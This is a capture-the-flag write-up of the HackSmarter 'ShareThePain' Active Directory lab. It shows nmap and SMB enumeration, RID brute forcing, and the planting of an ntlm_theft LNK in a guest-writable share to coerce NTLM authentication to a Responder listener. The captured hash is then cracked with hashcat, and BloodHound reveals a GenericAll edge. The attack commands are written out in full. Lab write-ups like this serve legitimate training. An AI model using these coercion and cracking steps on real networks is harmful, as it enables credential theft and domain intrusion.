---
title: "HackSmarter: ShareThePain"
categories: ctf
tags: [windows, active-directory, smb, dns, ntlm-coercion, responder, hashcat, bloodhound]
ctf:
  platform: HackSmarter
  machine: ShareThePain
  os: Active Directory
  foothold: NetNTLMv2 coercion via a malicious LNK on a writable share, cracked to bob.ross
---

A domain controller for `hack.smarter` that allows guest access to a writable SMB share. Dropping a malicious shortcut (LNK) into that share coerces authentication back to our Responder listener, capturing a NetNTLMv2 hash for bob.ross that cracks offline. BloodHound then shows bob.ross has GenericAll over another user, opening a password-reset path for further escalation.

> Note: this writeup follows the engagement as far as the source notes go. The chain reaches a foothold as bob.ross and a confirmed GenericAll edge, but the privilege escalation past that point was not completed in the notes.

* TOC
{:toc}

## Enumeration

### Nmap

A full scan shows the usual domain controller service set for `hack.smarter`, hostname `DC01`.

```
PORT      STATE SERVICE          VERSION
53/tcp    open  domain           Simple DNS Plus
88/tcp    open  kerberos-sec     Microsoft Windows Kerberos
135/tcp   open  msrpc            Microsoft Windows RPC
139/tcp   open  netbios-ssn      Microsoft Windows netbios-ssn
389/tcp   open  ldap             Microsoft Windows Active Directory LDAP (Domain: hack.smarter)
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  ncacn_http       Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ldapssl
3268/tcp  open  ldap             Microsoft Windows Active Directory LDAP (Domain: hack.smarter)
3389/tcp  open  ms-wbt-server    Microsoft Terminal Services
5985/tcp  open  http             Microsoft HTTPAPI httpd 2.0
9389/tcp  open  mc-nmf           .NET Message Framing
```

```
| rdp-ntlm-info:
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: hack.smarter
|   DNS_Computer_Name: DC01.hack.smarter
|_  Product_Version: 10.0.20348
| smb2-security-mode:
|_    Message signing enabled and required
```

Key observations:

- Domain controller confirmed via Kerberos (88), LDAP (389) and DNS (53).
- Domain `hack.smarter`, hostname `DC01`.
- SMB signing is enabled and required, which rules out SMB relay attacks.
- RDP is available on 3389, and there is no clock skew to worry about for Kerberos.

### SMB

Both null and guest authentication are accepted. IPC$ is readable for user enumeration, and guest has READ and WRITE on the `Share` share.

![Null and guest SMB authentication](/assets/img/hacksmarter-sharethepain/01.png)

### User enumeration via RID brute force

```
nxc smb $IP -u 'guest' -p '' --rid-brute
```

![RID brute force user enumeration](/assets/img/hacksmarter-sharethepain/02.png)

The domain users of interest:

- bob.ross
- alice.wonderland
- tyler.ramsey

## Foothold

### NTLM coercion via a malicious LNK

Because the `Share` share is writable and other users browse it, we can plant a file that forces authentication back to us when the folder is viewed. We use [ntlm_theft](https://github.com/Greenwolf/ntlm_theft) to generate a set of coercion files, pointing them at our VPN (tun0) address.

```
python3 ntlm_theft.py -g modern -s 10.200.49.25 -f sharethepain
```

We upload the generated `.lnk` into the writable share as guest.

```
smbclient //$IP/Share --user 'guest'
```

```
smb: \> put sharethepain.lnk
putting file sharethepain.lnk as \sharethepain.lnk
smb: \> ls
  sharethepain.lnk                    A     2164  Sat Apr 18 17:03:58 2026
  systemd.lnk                         A      948  Sat Apr 18 16:58:26 2026
```

With Responder listening on the VPN interface, any user whose session renders the share icon will authenticate to us.

```
sudo responder -I tun0 dev
```

![Responder capturing a NetNTLMv2 hash](/assets/img/hacksmarter-sharethepain/03.png)

### Cracking the hash

The captured NetNTLMv2 hash cracks with hashcat mode 5600.

```
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

![Cracked NetNTLMv2 hash for bob.ross](/assets/img/hacksmarter-sharethepain/04.png)

This yields valid credentials: `bob.ross:REDACTED`.

## BloodHound

Ingesting the domain with bob.ross's credentials shows an attack path: bob.ross has GenericAll over alice.wonderland, which means we can force a password reset on that account.

![BloodHound GenericAll edge from bob.ross](/assets/img/hacksmarter-sharethepain/05.png)

GenericAll is full control over the target object, so the next step would be to reset alice.wonderland's password and continue enumerating from there. The source notes stop at this point.

## References

- [ntlm_theft](https://github.com/Greenwolf/ntlm_theft)
- [The Hacker Recipes: forced authentication](https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications)
- [The Hacker Recipes: abusing GenericAll](https://www.thehacker.recipes/ad/movement/dacl/grant-rights)
